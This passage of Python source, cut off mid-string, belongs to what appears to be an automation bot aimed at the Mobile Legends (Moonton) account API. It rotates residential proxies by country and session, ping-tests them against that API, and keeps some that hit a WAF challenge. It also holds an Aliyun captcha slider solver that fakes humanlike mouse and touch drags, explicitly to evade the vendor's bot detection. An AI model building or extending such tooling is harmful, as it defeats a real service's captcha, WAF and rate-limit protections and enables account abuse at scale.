DATAIMPULSE_REGIONS = ['sg', 'my', 'id', 'jp', 'kr', 'hk', 'tw', 'th']
# Countries proven to ERR_TUNNEL → skipped during rotation
_TUNNEL_BLACKLIST = {
    'af','ax','al','dz','ad','ai','ao','aq','am','aw','az',
    'bs','bh','bd','bb','by','bz','bj','bt','bo','ba',
    'cf','td','km','cd','cg','ck','ci','cn','cu','cy',
    'dj','dm','er','et','fj','ga','gm','ge','gh','gn','gw','gy',
    'ht','hn','is','iq','ir','jm','jo','kz','ke','ki','kw','kg',
    'la','lb','ls','lr','ly','li','mg','mw','mv','ml','mh','mr','mu','mn','me','mz',
    'na','nr','np','ni','ne','ng','mk','om','pk','pw','ps','pa','pg','py','pe',
    'rw','ws','st','sa','sn','rs','sl','sb','so','ss','lk','sd','sr','sz',
    'sy','tj','tz','tl','tg','to','tt','tn','tm','ug','uy','uz',
    'vu','ve','ye','zm','zw'
}
region_counter = 0
session_counter = 0
cached_countries = None
# FIX: Lazy-initialize Lock inside the event loop (not module-level) for
# Python 3.9 and older compatibility, which forbids creating a Lock outside an event loop.
_rotation_lock: asyncio.Lock | None = None

def _get_rotation_lock() -> asyncio.Lock:
    global _rotation_lock
    if _rotation_lock is None:
        _rotation_lock = asyncio.Lock()
    return _rotation_lock

def load_countries() -> list[dict]:
    candidates = [
        os.path.join(BASE, 'countries.json'),
        os.path.join(PROJECT_ROOT, 'Base', 'countries.json'),
        'countries.json'
    ]
    for p in candidates:
        if os.path.exists(p):
            try:
                with open(p, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                if isinstance(data, list) and data:
                    return data
            except Exception:
                pass
    return []

def get_countries_data():
    global cached_countries
    if cached_countries:
        return cached_countries
    raw = load_countries()
    c_map = {}
    codes = []
    for item in raw:
        code = item.get('code')
        if code:
            cd = code.lower()
            c_map[cd] = item.get('name') or cd.upper()
            codes.append(cd)
    cached_countries = {'map': c_map, 'codes': codes}
    return cached_countries

def parse_dataimpulse_user(user_str: str) -> tuple[str, list[str]]:
    if not user_str:
        return '', DATAIMPULSE_REGIONS
    parts = user_str.split('__')
    token = re.sub(r'(?:;sessid|__s)\.[A-Za-z0-9_-]+', '', parts[0], flags=re.I)
    regions = []
    for p in parts[1:]:
        if p.startswith('cr.'):
            regions = [s.strip().lower() for s in p[3:].split(';')[0].split(',') if s.strip()]
    return token, (regions if regions else DATAIMPULSE_REGIONS)

def rotated_user(base_user: str, server: str = '', session_id: str = '') -> dict:
    """FIX: Protect region_counter & session_counter. Supports sticky session_id."""
    global region_counter, session_counter
    if not base_user:
        return {'user': '', 'region': 'DIRECT', 'countryName': 'Direct', 'session': ''}
    
    # STRICT: Username & country rotation ONLY for DataImpulse proxies (__cr. or dataimpulse domain)
    is_dataimpulse = ('__cr.' in base_user) or ('dataimpulse' in str(server).lower())
    if not is_dataimpulse:
        return {
            'user': base_user,
            'region': 'PROXY',
            'countryName': 'Standard',
            'session': ''
        }

    sess = session_id if session_id else f"{int(time.time()*1000):x}{session_counter:x}"
    if not session_id:
        session_counter += 1
    
    c_data = get_countries_data()
    c_map, all_codes = c_data['map'], c_data['codes']
    token, regions = parse_dataimpulse_user(base_user)

    # Build pool: username regions → DATAIMPULSE_REGIONS → all_codes, skip blacklist
    pool = (
        [r for r in regions if r not in _TUNNEL_BLACKLIST] +
        [r for r in DATAIMPULSE_REGIONS if r not in regions and r not in _TUNNEL_BLACKLIST] +
        [r for r in all_codes if r not in regions and r not in DATAIMPULSE_REGIONS and r not in _TUNNEL_BLACKLIST]
    )
    if not pool:
        pool = list(DATAIMPULSE_REGIONS) or ['sg', 'my']  # fallback without clearing _TUNNEL_BLACKLIST
    if session_id:
        explicit_regs = [r for r in regions if r not in _TUNNEL_BLACKLIST]
        fast_pool = explicit_regs or [r for r in DATAIMPULSE_REGIONS if r not in _TUNNEL_BLACKLIST] or pool
        idx = zlib.crc32(session_id.encode('utf-8')) % len(fast_pool)
        reg = fast_pool[idx]
    else:
        reg = pool[region_counter % len(pool)]
        region_counter += 1
    name = c_map.get(reg) or reg.upper()
    return {
        'user': f"{token}__cr.{reg};sessid.{sess}",
        'region': reg.upper(),
        'countryName': name,
        'session': sess
    }

async def rotated_user_async(base_user: str, server: str = '', session_id: str = '') -> dict:
    """FIX: Async version of rotated_user() with lock for race-condition protection."""
    async with _get_rotation_lock():
        return rotated_user(base_user, server, session_id)

# ── General Proxy Parsing (Universal Multi-Format Support) ─────────────────
def parse_proxy(raw: str):
    """Return a proxy dict for Patchright/Playwright.
    Supports types: HTTP, HTTPS, SOCKS5, SOCKS5H, SOCKS4, SOCKS4A.
    Supports formats:
      - scheme://[user:pass@]host:port
      - host:port
      - host:port:user:pass (DataImpulse / Webshare / generic dump format)
      - user:pass:host:port
      - user:pass@host:port
      - host:port:user
    Auto-cleanup: tabs, commas, spaces, quotes, hash comments.
    """
    try:
        raw = (raw or '').strip().strip('"').strip("'")
        if not raw or raw.startswith('#'):
            return None
        raw = re.split(r'\s+#', raw, maxsplit=1)[0].strip()
        if not raw:
            return None

        # Clean tab separators (preserve spaces in passwords, preserve commas in __cr.sg,my)
        raw = raw.replace('\t', ':').strip()
        if ':' not in raw and ',' in raw:
            raw = raw.replace(',', ':')

        scheme = 'http'
        if '://' in raw:
            parts = raw.split('://', 1)
            s_lower = parts[0].lower()
            if s_lower in ('socks5', 'socks5h'):
                scheme = 'socks5'
            elif s_lower in ('socks4', 'socks4a'):
                scheme = 'socks4'
            elif s_lower in ('http', 'https'):
                scheme = s_lower
            else:
                return None
            raw = parts[1]

        user, pwd = None, None
        host, port = None, None

        # Check host:port:user:pass format without breaking '@' in password (including [ipv6]:port:user:pass)
        pre_c = raw.split(':')
        is_colon_4_host_first = (
            '[' not in raw
            and len(pre_c) >= 4
            and ('.' in pre_c[0] or pre_c[0].lower() == 'localhost')
            and '@' not in pre_c[0]
            and '@' not in pre_c[1]
            and '@' not in pre_c[2]
            and pre_c[1].isdigit()
            and (1 <= int(pre_c[1]) <= 65535)
        )
        if not is_colon_4_host_first and raw.startswith('[') and ']:' in raw:
            _b_end = raw.find(']')
            _r_b = raw[_b_end + 2:].split(':')
            if len(_r_b) >= 3 and _r_b[0].isdigit() and (1 <= int(_r_b[0]) <= 65535) and '@' not in _r_b[0]:
                is_colon_4_host_first = True
        if not is_colon_4_host_first and '@' in raw:
            creds, hostpart = raw.rsplit('@', 1)
            u_p = creds.split(':', 1)
            user = urllib.parse.unquote(u_p[0])
            if len(u_p) > 1:
                pwd = urllib.parse.unquote(u_p[1])
            raw = hostpart.split('/', 1)[0]
        elif '/' in raw and not raw.startswith('['):
            if len(raw.split(':')) <= 3:
                raw = raw.split('/', 1)[0]

        if raw.startswith('['):
            end_b = raw.find(']')
            if end_b == -1:
                return None
            host = raw[1:end_b]
            rest = raw[end_b + 1:]
            if not rest.startswith(':'):
                return None
            rparts = rest[1:].split(':')
            if len(rparts) == 1:
                rparts[0] = rparts[0].split('/', 1)[0]
            if not rparts[0].isdigit():
                return None
            port = int(rparts[0])
            if len(rparts) >= 2 and user is None:
                user = rparts[1]
            if len(rparts) >= 3 and pwd is None:
                pwd = ':'.join(rparts[2:])
        else:
            parts = raw.split(':')
            if len(parts) == 1:
                return None
            elif len(parts) == 2:
                host = parts[0]
                port = int(parts[1].split('/', 1)[0])
            elif len(parts) == 3:
                host = parts[0]
                port = int(parts[1])
                user = parts[2]
            elif len(parts) >= 4:
                p3_clean = parts[3].split('/', 1)[0]
                p3_ok = p3_clean.isdigit() and (1 <= int(p3_clean) <= 65535)
                p1_ok = parts[1].isdigit() and (1 <= int(parts[1]) <= 65535)
                p0_host = ('.' in parts[0] or parts[0].lower() == 'localhost')
                p2_host = ('.' in parts[2] or parts[2].lower() == 'localhost')
                p0_ip = bool(re.fullmatch(r'\d{1,3}(\.\d{1,3}){3}', parts[0]))
                p2_ip = bool(re.fullmatch(r'\d{1,3}(\.\d{1,3}){3}', parts[2]))
                if p3_ok and (not p1_ok or (not p0_host and p2_host) or (p2_ip and not p0_ip)):
                    user = parts[0]
                    pwd = parts[1]
                    host = parts[2]
                    port = int(p3_clean)
                elif p1_ok:
                    host = parts[0]
                    port = int(parts[1])
                    user = parts[2]
                    pwd = ':'.join(parts[3:])
                else:
                    return None

        if not host or not port or not (1 <= port <= 65535):
            return None

        host_fmt = f"[{host}]" if ':' in host else host
        proxy = {"server": f"{scheme}://{host_fmt}:{port}"}
        if user is not None:
            proxy["username"] = user
        if pwd is not None:
            proxy["password"] = pwd
        return proxy
    except Exception:
        return None

def safe_proxy_str(proxy: dict) -> str:
    if not proxy:
        return "<none>"
    srv = proxy.get("server", "")
    usr = proxy.get("username", "")
    if usr:
        if "://" in srv:
            sch, rst = srv.split("://", 1)
            return f"{sch}://{usr}:***@{rst}"
        return f"{usr}:***@{srv}"
    return srv

def load_proxies(path: str) -> list[str]:
    if not os.path.exists(path):
        return []
    out = []
    with open(path, 'r', encoding='utf-8-sig', errors='ignore') as f:
        for ln in f:
            ln = ln.strip()
            if ln and not ln.startswith('#'):
                out.append(ln)
    return out

PROXY_API_PROBE_TIMEOUT = 5
MAX_PROXY_PING_MS = 5500

def _probe_ok_http_code(code: int) -> bool:
    """Return True iff MT API HTTP status indicates reachable, unblocked endpoint."""
    return 100 <= int(code) < 500 and int(code) not in (400, 402, 403, 405, 407, 429)


_PROBE_HEAD_REQ = (
    b'HEAD / HTTP/1.1\r\n'
    b'Host: accountmtapi.mobilelegends.com\r\n'
    b'User-Agent: Mozilla/5.0\r\n'
    b'Connection: close\r\n\r\n'
)

async def _probe_proxy_ms(proxy: dict, timeout_s: float = 0) -> tuple[bool, str, int]:
    """Test direct proxy connectivity & RTT latency (ms) to Moonton API."""
    probe_timeout = float(timeout_s) if timeout_s else PROXY_API_PROBE_TIMEOUT
    try:
        server = proxy.get('server', '')
        username = proxy.get('username', '')
        password = proxy.get('password', '')

        if username:
            enc_user = urllib.parse.quote(username, safe='')
            enc_pass = urllib.parse.quote(password, safe='') if password else ''
            if '://' in server:
                scheme, rest = server.split('://', 1)
                proxy_url = f"{scheme}://{enc_user}:{enc_pass}@{rest}"
            else:
                proxy_url = f"http://{enc_user}:{enc_pass}@{server}"
        else:
            proxy_url = server if '://' in server else f"http://{server}"

        loop = asyncio.get_running_loop()

        def _recv_exact(sock, n: int, dl: float | None = None) -> bytes:
            buf = bytearray()
            while len(buf) < n:
                if dl is not None:
                    rem = dl - time.perf_counter()
                    if rem <= 0:
                        raise TimeoutError("timed out")
                    sock.settimeout(max(0.05, rem))
                chunk = sock.recv(n - len(buf))
                if not chunk:
                    break
                buf.extend(chunk)
            return bytes(buf)

        def _do_check():
            t0 = time.perf_counter()
            dl = t0 + probe_timeout
            def _rem_tmo() -> float:
                r = dl - time.perf_counter()
                if r <= 0:
                    raise TimeoutError("timed out")
                return max(0.05, r)
            if proxy_url.lower().startswith('socks'):
                try:
                    from curl_cffi import requests as _creq
                    cffi_url = proxy_url
                    if cffi_url.lower().startswith('socks5://'):
                        cffi_url = 'socks5h://' + cffi_url[9:]
                    elif cffi_url.lower().startswith('socks4://'):
                        cffi_url = 'socks4a://' + cffi_url[9:]
                    r = _creq.head(
                        'https://accountmtapi.mobilelegends.com/',
                        proxies={'http': cffi_url, 'https': cffi_url},
                        timeout=_rem_tmo(),
                    )
                    return r.status_code, int((time.perf_counter() - t0) * 1000)
                except ImportError:
                    import socket
                    import ssl
                    creds_part, hp_part = (proxy_url.split('://', 1)[1].rsplit('@', 1) if '@' in proxy_url else ('', proxy_url.split('://', 1)[1]))
                    hp = hp_part.split('/', 1)[0].rsplit(':', 1)
                    s_port = int(hp[1]) if (len(hp) == 2 and hp[1].isdigit()) else 1080
                    with socket.create_connection((hp[0].strip('[]'), s_port), timeout=_rem_tmo()) as s:
                        s.settimeout(_rem_tmo())
                        host_b = b'accountmtapi.mobilelegends.com'
                        u_b = urllib.parse.unquote(creds_part.split(':', 1)[0]).encode()[:255] if creds_part else b''
                        if proxy_url.lower().startswith('socks4'):
                            s.sendall(b'\x04\x01\x01\xbb\x00\x00\x00\x01' + u_b + b'\x00' + host_b + b'\x00')
                            cr = _recv_exact(s, 8, dl)
                            if len(cr) < 2 or cr[1] != 0x5A:
                                raise RuntimeError("Tunnel connection failed")
                        else:
                            p_b = urllib.parse.unquote(creds_part.split(':', 1)[1]).encode()[:255] if ':' in creds_part else b''
                            s.sendall(b'\x05\x02\x00\x02' if u_b else b'\x05\x01\x00')
                            m = _recv_exact(s, 2, dl)
                            if len(m) < 2 or m[0] != 5 or m[1] == 0xFF:
                                raise RuntimeError("SOCKS5 handshake rejected")
                            if m[1] == 2:
                                s.sendall(b'\x01' + bytes([len(u_b)]) + u_b + bytes([len(p_b)]) + p_b)
                                ar = _recv_exact(s, 2, dl)
                                if len(ar) < 2 or ar[1] != 0:
                                    raise RuntimeError("SOCKS5 Auth Failed")
                            s.sendall(b'\x05\x01\x00\x03' + bytes([len(host_b)]) + host_b + b'\x01\xbb')
                            hdr = _recv_exact(s, 4, dl)
                            if len(hdr) < 4 or hdr[1] != 0:
                                raise RuntimeError("Tunnel connection failed")
                            atyp = hdr[3]
                            if atyp == 1:
                                _recv_exact(s, 6, dl)
                            elif atyp == 3:
                                ln_b = _recv_exact(s, 1, dl)
                                _recv_exact(s, (ln_b[0] if ln_b else 0) + 2, dl)
                            elif atyp == 4:
                                _recv_exact(s, 18, dl)
                        s.settimeout(_rem_tmo())
                        ctx_ssl = ssl.create_default_context()
                        with ctx_ssl.wrap_socket(s, server_hostname='accountmtapi.mobilelegends.com') as ss:
                            ss.settimeout(_rem_tmo())
                            ss.sendall(_PROBE_HEAD_REQ)
                            head_raw = ss.recv(256).decode('ascii', errors='ignore')
                            first_line = head_raw.split('\r\n', 1)[0]
                            parts_h = first_line.split()
                            if len(parts_h) >= 2 and parts_h[0].upper().startswith('HTTP/') and parts_h[1].isdigit():
                                return int(parts_h[1]), int((time.perf_counter() - t0) * 1000)
                        raise RuntimeError("Invalid HTTP response from proxy")
            if proxy_url.lower().startswith(('https://', 'http://')):
                import socket
                import ssl
                is_tls_proxy = proxy_url.lower().startswith('https://')
                creds_part, hp_part = (proxy_url.split('://', 1)[1].rsplit('@', 1) if '@' in proxy_url else ('', proxy_url.split('://', 1)[1]))
                hp = hp_part.split('/', 1)[0].rsplit(':', 1)
                p_host = hp[0].strip('[]')
                p_port = int(hp[1]) if (len(hp) == 2 and hp[1].isdigit()) else (443 if is_tls_proxy else 80)
                ctx_proxy = ssl.create_default_context()
                with socket.create_connection((p_host, p_port), timeout=_rem_tmo()) as raw_s:
                    raw_s.settimeout(_rem_tmo())
                    ps_cm = ctx_proxy.wrap_socket(raw_s, server_hostname=p_host) if is_tls_proxy else contextlib.nullcontext(raw_s)
                    with ps_cm as ps:
                        req_hdr = "CONNECT accountmtapi.mobilelegends.com:443 HTTP/1.1\r\nHost: accountmtapi.mobilelegends.com:443\r\n"
                        if creds_part:
                            u_d, _, p_d = creds_part.partition(':')
                            b64 = base64.b64encode(f"{urllib.parse.unquote(u_d)}:{urllib.parse.unquote(p_d)}".encode()).decode()
                            req_hdr += f"Proxy-Authorization: Basic {b64}\r\n"
                        ps.sendall((req_hdr + "\r\n").encode())
                        c_buf = b''
                        while b'\r\n\r\n' not in c_buf and len(c_buf) < 8192:
                            ps.settimeout(_rem_tmo())
                            ch = ps.recv(1024)
                            if not ch:
                                break
                            c_buf += ch
                        hdr_bytes, _, extra_bytes = c_buf.partition(b'\r\n\r\n')
                        c_first = hdr_bytes.decode('ascii', errors='ignore').split('\r\n', 1)[0].split()
                        if len(c_first) < 2 or not c_first[1].isdigit():
                            raise RuntimeError("Tunnel connection failed")
                        c_code = int(c_first[1])
                        if c_code != 200:
                            raise RuntimeError("407 TRAFFIC_EXHAUSTED" if c_code == 407 else f"Tunnel connection failed: {c_code}")
                        in_bio, out_bio = ssl.MemoryBIO(), ssl.MemoryBIO()
                        if extra_bytes:
                            in_bio.write(extra_bytes)
                        ssl_obj = ctx_proxy.wrap_bio(in_bio, out_bio, server_hostname='accountmtapi.mobilelegends.com')
                        def _bio_flush():
                            pending = out_bio.read()
                            if pending:
                                ps.settimeout(_rem_tmo())
                                ps.sendall(pending)
                        def _bio_step(fn, *a):
                            while True:
                                try:
                                    res = fn(*a)
                                    _bio_flush()
                                    return res
                                except ssl.SSLWantReadError:
                                    _bio_flush()
                                    ps.settimeout(_rem_tmo())
                                    data = ps.recv(4096)
                                    if not data:
                                        raise RuntimeError("Tunnel TLS EOF")
                                    in_bio.write(data)
                                except ssl.SSLWantWriteError:
                                    _bio_flush()
                        _bio_step(ssl_obj.do_handshake)
                        _bio_step(ssl_obj.write, _PROBE_HEAD_REQ)
                        head_raw = _bio_step(ssl_obj.read, 512).decode('ascii', errors='ignore')
                        parts_h = head_raw.split('\r\n', 1)[0].split()
                        if len(parts_h) >= 2 and parts_h[0].upper().startswith('HTTP/') and parts_h[1].isdigit():
                            return int(parts_h[1]), int((time.perf_counter() - t0) * 1000)
                raise RuntimeError("Invalid HTTP response from proxy")
            raise RuntimeError(f"Unsupported proxy scheme: {proxy_url.split('://', 1)[0]}")

        from concurrent.futures import ThreadPoolExecutor
        _ex = proxy.get('_probe_exec')
        code, ms = await asyncio.wait_for(
            loop.run_in_executor(_ex, _do_check),
            timeout=probe_timeout + 1.5,
        )
        if code == 407:
            return False, "407 TRAFFIC_EXHAUSTED (Quota exhausted)", ms
        if not _probe_ok_http_code(code):
            return False, f"HTTP {code} Proxy Error", ms
        return True, f"OK ({ms}ms)", ms
    except asyncio.TimeoutError:
        return False, "Timeout", 99999
    except Exception as e:
        msg = str(e)
        mlow = msg.lower()
        if any(k in mlow for k in ('407', 'traffic_exhausted', 'unauthorized')):
            return False, "407 TRAFFIC_EXHAUSTED (DataImpulse quota exhausted)", 99999
        elif 'socks5 auth failed' in mlow:
            return False, "SOCKS5 Auth Failed", 99999
        elif any(k in mlow for k in ('tunnel', 'connection refused', 'connection reset')):
            m_code = re.search(r'\b(402|403|429|50[0-9])\b', msg)
            return False, (f"HTTP {m_code.group(1)} Proxy Error" if m_code else "Tunnel connection failed"), 99999
        elif 'timed out' in mlow or 'timeout' in mlow:
            return False, "Timeout", 99999
        return False, msg[:45], 99999

async def test_proxy(proxy: dict, browser=None) -> tuple[bool, str]:
    ok, reason, _ = await _probe_proxy_ms(proxy)
    return ok, reason

async def test_proxies(raw_proxies, browser=None, concurrency=16, timeout_s: float = 0, max_ping_ms: int = 0, allow_waf_fallback: bool = False):
    """Ping-test proxies directly against Moonton API, drop dead/high-latency ones, and sort fastest first."""
    ping_cap = int(max_ping_ms) if max_ping_ms else MAX_PROXY_PING_MS
    parsed = [(r, parse_proxy(r)) for r in raw_proxies]
    valid_entries = [(idx, raw, p) for idx, (raw, p) in enumerate(parsed, 1) if p]
    for idx, (raw, p) in enumerate(parsed, 1):
        if not p:
            p_out(f" {c(RED)}[BAD ]{W} [{idx:>3}/{len(parsed)}] {raw} -> invalid format")
    if not valid_entries:
        return []

    from concurrent.futures import ThreadPoolExecutor
    sem = asyncio.Semaphore(concurrency)
    probe_targets = valid_entries

    async def _run_probe(idx, raw, p, p_exec):
        async with sem:
            ok, reason, ms = await _probe_proxy_ms({**p, '_probe_exec': p_exec}, timeout_s=timeout_s)
            return idx, raw, p, ok, reason, ms

    with ThreadPoolExecutor(max_workers=max(4, min(32, int(concurrency))), thread_name_prefix="px_probe") as p_exec:
        results = await asyncio.gather(*(_run_probe(i, r, p, p_exec) for i, r, p in probe_targets))

    live = []
    waf_live = []
    for idx, raw, p, ok, reason, ms in results:
        if ok and ms <= ping_cap:
            live.append((ms, idx, raw, p))
        else:
            if allow_waf_fallback and ms <= ping_cap and reason in ('HTTP 405 Proxy Error', 'HTTP 429 Proxy Error'):
                waf_live.append((ms, idx, raw, p))
            why = f"Slow {ms}ms > {ping_cap}ms" if ok else reason
            p_out(f" {c(RED)}[DROP]{W} [{idx:>3}/{len(parsed)}] {safe_proxy_str(p)} -> {c(GOLD)}{why}{W}")

    if not live:
        if waf_live:
            live = waf_live
            p_out(f" {c(GOLD)}[WAF ]{W} All {len(waf_live)} proxies reached MT API with WAF challenge (kept for browser solver)")
        else:
            return []

    live.sort(key=lambda x: x[0])
    lat_sorted = [x[0] for x in live]
    median_ms = lat_sorted[len(lat_sorted) // 2]
    cutoff_ms = min(ping_cap, max(1500, int(median_ms * 1.6)))

    # Keep all live local Multi-VPN slots (<=50 targets) so +50% standby backups aren't discarded as SLOW
    fast = list(live) if len(probe_targets) <= 50 else [x for x in live if x[0] <= cutoff_ms]
    if len(fast) < min(10, len(live)):
        fast = live[:min(10, len(live))]
    for ms, idx, raw, p in live[len(fast):]:
        p_out(f" {c(GOLD)}[SLOW]{W} [{idx:>3}/{len(parsed)}] {safe_proxy_str(p)} -> {ms}ms > {cutoff_ms}ms (dropped)")

    # Update DATAIMPULSE_REGIONS using only up to 12 fastest countries from Moonton API ping results
    fast_ccs = []
    for ms, _, _, p in fast:
        usr = p.get('username') or ''
        if '__cr.' in usr:
            for seg in usr.split('__'):
                if seg.startswith('cr.'):
                    for raw_cc in seg[3:].split(';')[0].split(','):
                        cc = raw_cc.strip().lower()
                        if cc and cc not in _TUNNEL_BLACKLIST and cc not in fast_ccs:
                            fast_ccs.append(cc)
                            if len(fast_ccs) >= 12:
                                break
                if len(fast_ccs) >= 12:
                    break
        if len(fast_ccs) >= 12:
            break
    if len(fast_ccs) >= 4:
        DATAIMPULSE_REGIONS[:] = fast_ccs
    elif len(fast_ccs) >= 1:
        merged_ccs = fast_ccs + [r for r in DATAIMPULSE_REGIONS if r not in fast_ccs and r not in _TUNNEL_BLACKLIST]
        DATAIMPULSE_REGIONS[:] = merged_ccs

    good = [(raw, p) for _, _, raw, p in fast]
    p_out(
        f" {c(GREEN)}[ OK ]{W} {len(good)}/{len(probe_targets)} proxies passed API ping filter "
        f"(best: {fast[0][0]}ms, median: {median_ms}ms, cutoff: {cutoff_ms}ms)"
    )
    return good

# ── Aliyun Captcha Slider Solver (CDP Touch - proxy.py 1:1) ─────────────────
async def _touch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{"x": float(x), "y": float(y), "radiusX": 6, "radiusY": 6, "force": 1, "id": 1}]
    await cdp.send("Input.dispatchTouchEvent", {"type": etype, "touchPoints": pts})

_WIN_HR_TIMER = None

async def _win_hr_sleep(sec: float):
    """Sub-ms Windows sleep via waitable timer so drag timing avoids 15.6ms OS tick quantization."""
    if sec <= 0.001:
        return
    if os.name == 'nt':
        global _WIN_HR_TIMER
        if _WIN_HR_TIMER is None:
            try:
                import ctypes
                from ctypes import wintypes
                k32 = ctypes.windll.kernel32
                k32.CreateWaitableTimerExW.restype = wintypes.HANDLE
                _WIN_HR_TIMER = k32.CreateWaitableTimerExW(None, None, 0x2, 0x1F0003) or False
            except Exception:
                _WIN_HR_TIMER = False
        if _WIN_HR_TIMER:
            import ctypes
            li = ctypes.c_int64(-int(sec * 10_000_000))
            ctypes.windll.kernel32.SetWaitableTimer(_WIN_HR_TIMER, ctypes.byref(li), 0, None, None, False)
            ctypes.windll.kernel32.WaitForSingleObject(_WIN_HR_TIMER, 2000)
            await asyncio.sleep(0)
            return
    await asyncio.sleep(sec)

async def _human_drag(page, ctx, sx, sy, dist, fast: bool = True, retry_slow: bool = False):
    try:
        use_touch = (
            _PLAT['is_termux_native']
            or (_PLAT['is_android'] and not _USING_PATCHRIGHT and not _USING_STEALTH_PATCH)
        )
        if not use_touch:
            R = lambda a, b: a + random.random() * (b - a)
            if _USING_PATCHRIGHT or _USING_STEALTH_PATCH:
                # Skewed minimum-jerk drag with jittered sample cadence, micro-overshoot pullback, and natural pre-release hold (avoids Aliyun F001)
                ax0 = max(15.0, sx + R(-105.0, 135.0))
                ay0 = max(15.0, sy + R(-170.0, -45.0))
                app_steps = random.randint(8, 12) if _PLAT['is_win'] else random.randint(4, 6)
                cx_off = R(-24.0, 24.0)
                cy_off = R(-18.0, 18.0)
                tx_end = sx + R(-2.0, 2.0)
                ty_end = sy + R(-2.0, 2.0)
                for i in range(app_steps + 1):
                    t = i / app_steps
                    mt = 1.0 - t
                    px = mt * mt * ax0 + 2 * mt * t * ((ax0 + tx_end) / 2 + cx_off) + t * t * tx_end
                    py = mt * mt * ay0 + 2 * mt * t * ((ay0 + ty_end) / 2 + cy_off) + t * t * ty_end
                    await page.mouse.move(px, py)
                    await _win_hr_sleep(R(0.005, 0.012))
                await _win_hr_sleep(R(0.035, 0.085))
                await page.mouse.down()
                await _win_hr_sleep(R(0.035, 0.085))
                if _PLAT['is_win']:
                    dsteps = random.randint(32, 44) if fast else random.randint(38, 50)
                    total_target = R(0.52, 0.78) if fast else R(0.68, 0.98)
                elif retry_slow:
                    # Distinct denser 3rd-attempt Linux trajectory after consecutive F001/F010 while staying <0.85s
                    dsteps = random.randint(18, 22)
                    total_target = R(0.62, 0.80)
                else:
                    dsteps = random.randint(13, 16) if fast else random.randint(15, 18)
                    total_target = (R(0.44, 0.56) if fast else R(0.50, 0.64))
                arc_amp = R(-4.5, 4.5)
                overshoot = R(2.0, 6.5) if random.random() < 0.72 else R(0.0, 2.0)
                end_x = sx + dist
                peak_x = end_x + overshoot
                alpha = R(0.76, 0.94)
                t_drag0 = time.perf_counter()
                for i in range(1, dsteps + 1):
                    raw_t = i / dsteps
                    w = raw_t ** alpha
                    e = w * w * w * (10.0 - 15.0 * w + 6.0 * w * w)
                    jx = R(-0.6, 0.6) if (2 < i < dsteps - 2) else 0.0
                    dy = math.sin(raw_t * math.pi) * arc_amp + R(-0.7, 0.7)
                    await page.mouse.move(tx_end + (peak_x - tx_end) * e + jx, ty_end + dy)
                    sched_t = raw_t + (R(-0.006, 0.006) if i < dsteps else 0.0)
                    rem = (t_drag0 + total_target * max(0.0, sched_t)) - time.perf_counter()
                    if rem > 0.001:
                        await _win_hr_sleep(rem)
                if overshoot > 0.5:
                    corr_n = random.randint(3, 5)
                    for j in range(1, corr_n + 1):
                        await page.mouse.move(peak_x - (peak_x - end_x) * (j / corr_n), ty_end + R(-0.5, 0.5))
                        await _win_hr_sleep(R(0.010, 0.022))
                await page.mouse.move(end_x, ty_end + R(-0.4, 0.4))
                await _win_hr_sleep(R(0.055, 0.115))
                await page.mouse.up()
                return True
            await page.mouse.move(sx + R(-2.0, 2.0), sy + R(-2.0, 2.0))
            await asyncio.sleep(R(0.05, 0.08) if _USING_PATCHRIGHT else R(0.02, 0.04))
            await page.mouse.down()
            await asyncio.sleep(R(0.05, 0.08) if _USING_PATCHRIGHT else R(0.02, 0.04))
            steps = 14 if _USING_PATCHRIGHT else 12
            for si in range(1, steps + 1):
                t = si / steps
                e = 1.0 - (1.0 - t) ** 2.2
                wy = math.sin(t * math.pi) * R(0.8, 2.2) + R(-0.5, 0.5)
                jx = R(-0.6, 0.6) if (not _USING_PATCHRIGHT or si < steps) else 0.0
                await page.mouse.move(sx + dist * e + jx, sy + wy)
                await asyncio.sleep(R(0.011, 0.022) if _USING_PATCHRIGHT else R(0.010, 0.022))
            await page.mouse.move(sx + dist, sy + R(-0.4, 0.4))
            await asyncio.sleep(R(0.05, 0.08) if _USING_PATCHRIGHT else R(0.02, 0.04))
            await page.mouse.up()
            return True
        # ponytail: reuse single CDP session per page so 1000+ slider solves don't leak zombie CDP sessions
        cdp = getattr(page, '_touch_cdp', None)
        if cdp is None:
            cdp = await ctx.new_cdp_session(page)
            page._touch_cdp = cdp
        R = lambda a, b: a + random.random() * (b - a)
        pts = []
        x = 0.0
        ae = dist * R(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += R(3, 7) * (1 + i * 0.6)
            if x > ae:
                x = ae
                break
            pts.append({"x": x, "d": R(12, 25)})
        nf = 4 + int(random.random() * 4)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * R(0.8, 1.2)
            if x + step >= dist - 1 or (step < 4 and i > 0):
                break
            x += max(step, 2.0)
            pts.append({"x": x, "d": R(4, 9)})
        if not pts or x < dist * 0.72:
            pts.append({"x": max(x + 2.0, dist * 0.78), "d": R(7, 13)})
        pts.append({"x": dist + R(1.5, 4), "d": R(12, 22)})
        pts.append({"x": dist + R(-1, 1), "d": R(10, 18)})
        pts.append({"x": dist, "d": R(5, 10)})

        await _touch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(15, 30) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _touch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _touch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except BaseException as e:
        for _cdp_attr in ('_touch_cdp', '_mouse_cdp'):
            old_cdp = getattr(page, _cdp_attr, None)
            setattr(page, _cdp_attr, None)
            if old_cdp is not None:
                try:
                    await old_cdp.detach()
                except Exception:
                    pass
        if isinstance(e, (asyncio.CancelledError, KeyboardInterrupt, SystemExit)):
            raise
        dbg(f"drag err: {e}")
        return False

async def solve_waf(page, ctx, drag_lock: asyncio.Lock | None = None, bring_front: bool = False) -> bool:
    t0 = time.monotonic()
    try:
        return await _solve_waf_impl(page, ctx, drag_lock=drag_lock, bring_front=bring_front)
    finally:
        _PERF.record_stall('waf', time.monotonic() - t0)

_SLIDER_BOX_JS = """() => {
    const v = el => {
        if (!el) return false;
        const r = el.getBoundingClientRect();
        if (r.width <= 0 || r.height <= 0) return false;
        const cs = getComputedStyle(el);
        return cs.display !== 'none' && cs.visibility !== 'hidden' && parseFloat(cs.opacity || '1') > 0;
    };
